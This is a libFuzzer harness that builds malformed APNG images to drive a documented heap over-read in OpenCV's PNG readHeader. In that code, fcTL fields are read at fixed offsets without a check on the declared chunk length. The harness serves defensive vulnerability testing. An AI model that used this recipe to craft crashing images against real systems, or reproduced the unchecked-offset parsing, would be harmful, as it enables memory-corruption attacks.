#include <cstddef>
#include <cstdint>
#include <opencv2/opencv.hpp>
#include <fuzzer/FuzzedDataProvider.h>

// H1: APNG fcTL-before-IDAT variant of the readHeader fixed-offset over-read.
//
// Root cause: PngDecoder::readHeader() reads ancillary chunks at fixed offsets
// (fcTL: chunk.p+12 .. chunk.p+33) without ever checking chunk.size against
// those offsets. read_chunk() sizes the buffer from the file's 32-bit chunk
// length. An fcTL whose declared length is smaller than the 26 bytes the code
// dereferences makes the field reads run past the heap buffer.
//
// This harness builds a real APNG container in-memory so the fuzzer starts
// inside the fcTL dialect, splices the fuzzer-controlled length into the fcTL
// chunk length field (never clamped to a safe value), and drives it through the
// public cv::imdecode / cv::imdecodemulti entry points. imdecodemulti is a
// distinct public entry point not exercised by prior harnesses in this set and
// drives the animation/APNG path specifically.

namespace {

void put_be32(std::vector<uint8_t>& v, uint32_t x) {
  v.push_back((x >> 24) & 0xFF);
  v.push_back((x >> 16) & 0xFF);
  v.push_back((x >> 8) & 0xFF);
  v.push_back(x & 0xFF);
}

void put_type(std::vector<uint8_t>& v, const char* t) {
  v.push_back((uint8_t)t[0]);
  v.push_back((uint8_t)t[1]);
  v.push_back((uint8_t)t[2]);
  v.push_back((uint8_t)t[3]);
}

// Emit a chunk whose declared length field is `declared_len` but whose actual
// payload is `payload` (possibly a different size). CRC is not validated by the
// OpenCV chunk walker so we emit junk.
void put_chunk(std::vector<uint8_t>& v, uint32_t declared_len, const char* type,
               const std::vector<uint8_t>& payload) {
  put_be32(v, declared_len);
  put_type(v, type);
  v.insert(v.end(), payload.begin(), payload.end());
  // CRC placeholder
  put_be32(v, 0xDEADBEEF);
}

}  // namespace

extern "C" int LLVMFuzzerTestOneInput(const uint8_t* data, size_t size) {
  FuzzedDataProvider fdp(data, size);

  // Carve the controlling fields explicitly, giving libFuzzer the whole range.
  // fcTL declared length -- the field the vulnerable code trusts implicitly.
  const uint32_t fctl_declared_len = fdp.ConsumeIntegral<uint32_t>();
  // Actual number of payload bytes we really append for the fcTL chunk; this
  // lets the fuzzer drive a mismatch between declared length and buffer bytes.
  const uint8_t fctl_payload_nbytes = fdp.ConsumeIntegral<uint8_t>();
  // IHDR geometry (readHeader requires IHDR length==13, size==25 to enter loop).
  const uint32_t ihdr_w = fdp.ConsumeIntegral<uint32_t>();
  const uint32_t ihdr_h = fdp.ConsumeIntegral<uint32_t>();
  const uint8_t ihdr_bit_depth = fdp.ConsumeIntegral<uint8_t>();
  const uint8_t ihdr_color_type = fdp.ConsumeIntegral<uint8_t>();
  const int flags = fdp.ConsumeIntegral<int>();

  std::vector<uint8_t> png;
  png.reserve(size + 128);

  // PNG signature.
  static const uint8_t sig[8] = {0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a};
  png.insert(png.end(), sig, sig + 8);

  // IHDR: length must be exactly 13 for readHeader to proceed.
  {
    std::vector<uint8_t> ihdr;
    put_be32(ihdr, ihdr_w ? ihdr_w : 0x20);
    put_be32(ihdr, ihdr_h ? ihdr_h : 0x20);
    ihdr.push_back(ihdr_bit_depth ? ihdr_bit_depth : 8);
    ihdr.push_back(ihdr_color_type);  // color type
    ihdr.push_back(0);                // compression
    ihdr.push_back(0);                // filter
    ihdr.push_back(0);                // interlace
    put_chunk(png, 13, "IHDR", ihdr);
  }

  // acTL: present to steer the decoder into the animation (APNG) path. Declared
  // length 8 (standard), size==20 check in readHeader governs its field read.
  {
    std::vector<uint8_t> actl;
    put_be32(actl, 1);   // num_frames
    put_be32(actl, 0);   // num_plays
    put_chunk(png, 8, "acTL", actl);
  }

  // fcTL: THE site under test. Declared length is fuzzer-controlled (possibly
  // far smaller than the 26 bytes readHeader dereferences at p+12..p+33).
  // The actual appended payload size is independently fuzzer-controlled so a
  // short buffer with a small declared length over-reads on the fixed offsets.
  {
    std::vector<uint8_t> fctl;
    size_t nbytes = (size_t)(fctl_payload_nbytes % 40);  // 0..39 real bytes
    for (size_t i = 0; i < nbytes; ++i) {
      fctl.push_back(fdp.ConsumeIntegral<uint8_t>());
    }
    put_chunk(png, fctl_declared_len, "fcTL", fctl);
  }

  // IDAT terminates the pre-IDAT chunk loop so fcTL gets processed. Fill the
  // IDAT payload with remaining fuzz bytes (lets mutations vary decode path).
  {
    std::vector<uint8_t> idat;
    std::vector<uint8_t> rest = fdp.ConsumeRemainingBytes();
    idat.insert(idat.end(), rest.begin(), rest.end());
    put_chunk(png, (uint32_t)idat.size(), "IDAT", idat);
  }

  // IEND.
  put_chunk(png, 0, "IEND", std::vector<uint8_t>());

  // Wrap as the decoders expect: a single-row CV_8U Mat view over the bytes.
  cv::Mat buf(1, (int)png.size(), CV_8UC1, png.data());

  // Route A (new entry point): imdecodemulti exercises the animation/APNG code
  // path which specifically depends on the fcTL state read in readHeader.
  try {
    std::vector<cv::Mat> frames;
    cv::imdecodemulti(buf, flags, frames);
  } catch (const cv::Exception&) {
  } catch (...) {
  }

  // Route B (anchor): the recorded PoC's own single-image path, kept so the
  // seed remains valid and so both readHeader call sites get driven.
  try {
    cv::Mat img = cv::imdecode(buf, cv::IMREAD_UNCHANGED);
  } catch (const cv::Exception&) {
  } catch (...) {
  }

  return 0;
}